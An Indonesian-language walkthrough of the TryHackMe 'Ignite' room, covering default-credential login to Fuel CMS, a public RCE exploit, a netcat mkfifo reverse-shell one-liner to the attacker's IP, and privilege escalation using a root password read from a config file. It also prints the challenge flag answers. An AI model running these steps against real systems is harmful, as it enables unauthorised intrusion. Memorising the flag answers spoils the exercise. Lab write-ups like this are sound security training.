---
title: TryHackMe Ignite Challenge | Full Walkthrough
tags:
  - Boot2Root
  - Linux
  - TryHackMe
language: ID
---

<h1><center>TryHackMe Ignite Challenge <br> Full Walkthrough</center></h1>

> Description: A new start-up has a few issues with their web server.
> Difficulty: Easy
> Room Url: https://tryhackme.com/room/ignite

![image](https://hackmd.io/_uploads/HkGoFIKQbx.png)

Pertama sebelum kita mengerjakan atau melakukan apapun, kita disini diharuskan untuk terhubung pada network TryHackMe melalui VPN.
Disini kita disarankan menggunakan software OpenVPN.
Kita dapat menyambungkannya melalui OpenVPN dengan file konfigurasi/profile yang disediakan oleh TryHackMe untuk masing - masing akun.

[TryHackMe OpenVPN Room](https://tryhackme.com/room/openvpn)
[TryHackMe Configuration File Downlaod](https://tryhackme.com/access)

## Task 1: Root it!
### Q1: User.txt

Pertama disini kita mencoba scanning dengan nmap, untuk melihat port apa saja yang terbuka pada host ini.
```bash
nmap -sCV -O -A -T5 <machine_ip>
```
![image](https://hackmd.io/_uploads/rJFYqLKQZe.png)

Terlihat hanya ada 1 port yang terbuka yaitu port 80 yang merupakan web service yang di host dengan Apache.

Kita akan mencoba buka webnya dari web browser,
![image](https://hackmd.io/_uploads/B1an9UKmZe.png)

Disini kita diberi web Fuel CMS yang masih mentah dan belum di apa-apakan yang menandakan bahwa web ini dalam tahap pengembangan.
> Fuel CMS, sebuah CMS(Content Management System) open-source yang dibangun dengan CodeIgniter PHP Framework, dirancang untuk membuat pengelolaan konten situs web menjadi mudah dan fleksibel untuk developer dan pengguna awam.
> sc: Google AI-generated summary

Kita juga dapat informasi berharga, yaitu versi dari CMS ini yang dapat kita manfaatkan lebih lanjut nantinya jika kita butuhkan.

Jika kita scroll sedikit untuk membaca isi dari landing page ini, kita akan mendapati bahwa page ini memberikan kredensial default yang dapat digunakan untuk login ke dashboard admin.

![image](https://hackmd.io/_uploads/ry-diLYXZx.png)

Kita langsung coba login pada login page yang diberikan dan dengan kredensial yang diberikan.
![image](https://hackmd.io/_uploads/HJVqi8FmZx.png)

![image](https://hackmd.io/_uploads/HJHosIY7bl.png)
Dan benar saja kredensialnya belum diganti dan masih default, dan kita sekarang sudah masuk ke dashboard adminnya.

Setelah kita sedikit menjelajahi dashboard admin ini dan melihat - lihat. Kita akan menyadari bahwa tidak ada apapun yang bisa di eksploit disini.
Kita akan mencoba untuk mencari melalui jalan lain yaitu dengan mencari kerentanan CMS ini pada daftar CVE, karena versi dari aplikasinya diberitahukan pada landing page tadi.

![image](https://hackmd.io/_uploads/ByuypUFX-g.png)

Terlihat ada beberapa kerentanan pada versi ini, kita akan ambil kerentanan RCE(Remote Code Execution) agar kita bisa melakukan reverse shell dan masuk ke sistemnya nantinya.
> Remote Code Execution, yaitu kerentanan keamanan siber serius yang memungkinkan penyerang menjalankan kode berbahaya dari jarak jauh pada sistem target.
> sc: Google AI-generated summary

Lalu kita bisa copy kan saja file exploitnya ke direktori tempat kita bekerja sekarang (workspace).
```bash
searchsploit -m 50477.py
```
![image](https://hackmd.io/_uploads/rJweA8KX-e.png)

Setelah itu, kita tinggal jalankan filenya, dan masukkan IP machinenya sebagai argument agar IP yang dituju adalah IP machine nya.
```bash
python3 ./50477.py -u "<machine_ip>"
```
![image](https://hackmd.io/_uploads/S1tYR8YXZg.png)

Untuk dapatkan flag usernya kita bisa tinggal cat/lihat saja isi dari file ```flag.txt``` yang ada pada direktori ```/home/www-data/```.
![image](https://hackmd.io/_uploads/SkBlywY7Zx.png)

#### Answer: 6470e394cbf6dab6a91682cc8585059b

### Q2: Root.txt
Selanjutnya untuk mendapatkan root, kita harus melakukan reverse shell dan dapatkan shell root.
Pertama kita bisa generate command payload untuk reverse shell, kita dapat memanfaatkan reverse shell generator yang ada di internet.

Disini saya akan menggunakan revshells.com
{%preview https://www.revshells.com/ %}

Kita set shellnya untuk terhubung menggunakan nc. Dan kita masukkan IP machine kita dan port yang akan digunakan untuk listening pada shell kita nanti.
![image](https://hackmd.io/_uploads/B1pNePKmbx.png)

Setelahnya kita akan buka dahulu port untuk listening shellnya,
```
nc -lnvp 4444
```
![image](https://hackmd.io/_uploads/B1pabvFQ-x.png)


Selanjutnnya disini kita copy payloadnya, dan jalankan payload ini pada shell RCE yang terbuka sebelumnya,
```
rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|bash -i 2>&1|nc <local_vpn_ip> <listening_port> >/tmp/f
```
![image](https://hackmd.io/_uploads/HJAzbPtm-l.png)

Setelah itu kita bisa cek pada window/terminal tempat kita membuka port tadi untuk melihat apakah sudah ada sambungan atau sudah adakah shell yang tersambung,
![image](https://hackmd.io/_uploads/HykpMwF7-x.png)

Kita selanjutnya akan cek, apakah sistem ini memiliki binary python,
![image](https://hackmd.io/_uploads/SJi0XwK7Wl.png)

Kita dapat menggunakan binary python ini untuk melakukan shell stabilizing,
> Shell stabilizing adalah proses mengubah reverse shell mentah (raw shell) menjadi shell interaktif yang stabil dan nyaman dipakai, mirip seperti SSH.

Kita akan ambil commandnya dari web [GTFObins](https://gtfobins.github.io/gtfobins/python/#shell).
![image](https://hackmd.io/_uploads/HyF84Dtmbg.png)

```
python -c 'import os; os.system("/bin/bash")'
```
![image](https://hackmd.io/_uploads/S12PNPY7Ze.png)

Disini kita akan lakukan sedikit pencarian, pada awalnya saya kira kita diminta untuk eksploitasi kerentanan CVE yang ada pada sistem/kernel linux ini. Namun setelah saya mencari lebih lanjut dan membaca beberapa referensi, ternyata kita diminta untuk mencari kredensial adminnya pada file - file config yang ada pada direktori aplikasi web ini.
Kita langsung saja coba mencarinya menggunakan command ini,
```
find ./fuel -type f 2>/dev/null
```
![image](https://hackmd.io/_uploads/r1-eHvYX-g.png)

Disini kita akan mendapati banyak sekali file yang masuk kedalam listing, namun jika kita baca dan cari perlahan filenya, akan ada 1 file bernama ```database.php``` yang berada pada direktori ```./fuel/application/config/```.
![image](https://hackmd.io/_uploads/BkCBHwF7-g.png)

Kita buka isi dari file itu, dan kita cari kredensial untuk root didalam file itu,
```
cat ./fuel/application/config/database.php
```
![image](https://hackmd.io/_uploads/r1HuBDY7-e.png)

Kita dapat informasi, bahwa password rootnya adalah "mememe".
Kita tinggal dapatkan akses root menggunakan password tersebut,
```
su
Password: mememe
```

Lalu setelah dapat shell root, kita bisa langsung saja dapatkan isi file ```root.txt``` yang terdapat pada folder ```/root```, untuk kita dapatkan flag rootnya.
```
cat /root/root.txt
```


#### Answer: b9bbcb33e11b80be759c4e844862482d





